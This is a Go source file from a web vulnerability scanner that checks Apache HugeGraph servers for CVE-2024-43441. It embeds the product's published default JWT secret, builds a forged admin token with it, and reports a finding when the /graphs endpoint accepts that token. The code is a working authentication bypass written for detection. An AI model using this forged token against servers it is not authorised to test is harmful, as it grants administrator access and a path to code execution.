package apps

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/url"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(HugeGraphJWT{}) }

const ruleHugeGraphJWT = "app.hugegraph.cve-2024-43441"

// hugegraphSecret is the JWT secret HugeGraph signs with when
// auth.token_secret isn't set (before 1.5.0).
const hugegraphSecret = "FXQXbJtbCLxODc6tGci732pkH1cyf8Qg" //nolint:gosec // the published default, which the check tests for

// HugeGraphJWT checks Apache HugeGraph Server for CVE-2024-43441 (before
// 1.5.0): with authentication on and auth.token_secret unset, it signs
// and accepts JWTs with a secret in its source, so anyone forges an
// administrator's token (and from there, Gremlin: code on the server).
//
// On HugeGraph (/versions names it), it confirms /graphs refuses an
// anonymous request, then asks again with a JWT for admin signed with
// that secret: the graph list returned is the finding. Read only.
// Validated on 1.3.0 and 1.7.0, both with authentication on, in
// test/labs/hugegraph.
type HugeGraphJWT struct{}

func (HugeGraphJWT) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.hugegraph-jwt",
		Name: "Apache HugeGraph default JWT secret (CVE-2024-43441)",
		Description: "On HugeGraph with authentication on, lists /graphs with an admin JWT signed with the default " +
			"secret, after an anonymous request is refused: the list means anyone can sign in as admin. Read only.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "apache_hugegraph", Versions: []string{"<1.5.0"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "hugegraph", "java", "auth"},
		Rules:         []string{ruleHugeGraphJWT},
	}
}

// hugegraphToken is an HS256 JWT for HugeGraph's admin, signed with the
// default secret.
func hugegraphToken() string {
	enc := base64.RawURLEncoding.EncodeToString
	head, _ := json.Marshal(map[string]string{"alg": "HS256", "typ": "JWT"})
	claims, _ := json.Marshal(map[string]any{"user_name": "admin", "user_id": "-30:admin", "exp": 9739523483})
	signing := enc(head) + "." + enc(claims)
	mac := hmac.New(sha256.New, []byte(hugegraphSecret))
	mac.Write([]byte(signing))
	return signing + "." + enc(mac.Sum(nil))
}

func (HugeGraphJWT) Run(ctx context.Context, env *engine.Env) error {
	vx, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/versions"}).String())
	if err != nil || !bytes.Contains(vx.Body, []byte(`"gremlin"`)) {
		return nil // not HugeGraph
	}
	graphs := env.Target.ResolveReference(&url.URL{Path: "/graphs"}).String()
	plain, err := env.HTTP.Get(ctx, graphs)
	if err != nil || plain.Response.StatusCode != http.StatusUnauthorized {
		return nil // authentication off (apps.hugegraph's matter), or not reachable
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, graphs, nil)
	if err != nil {
		return nil
	}
	token := hugegraphToken()
	req.Header.Set("Authorization", "Bearer "+token)
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"graphs"`)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "Authorization: Bearer " + token
	ev.Highlight = `"graphs"`
	ev.Data = map[string]string{"shown": "/graphs, refused anonymously (401), answered for an admin JWT signed with " +
		"HugeGraph's default secret"}
	env.Emit(finding.Finding{RuleID: ruleHugeGraphJWT, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: graphs, Method: http.MethodGet, Parameter: "Authorization", ParameterIn: "header"},
		Evidence: ev})
	return nil
}
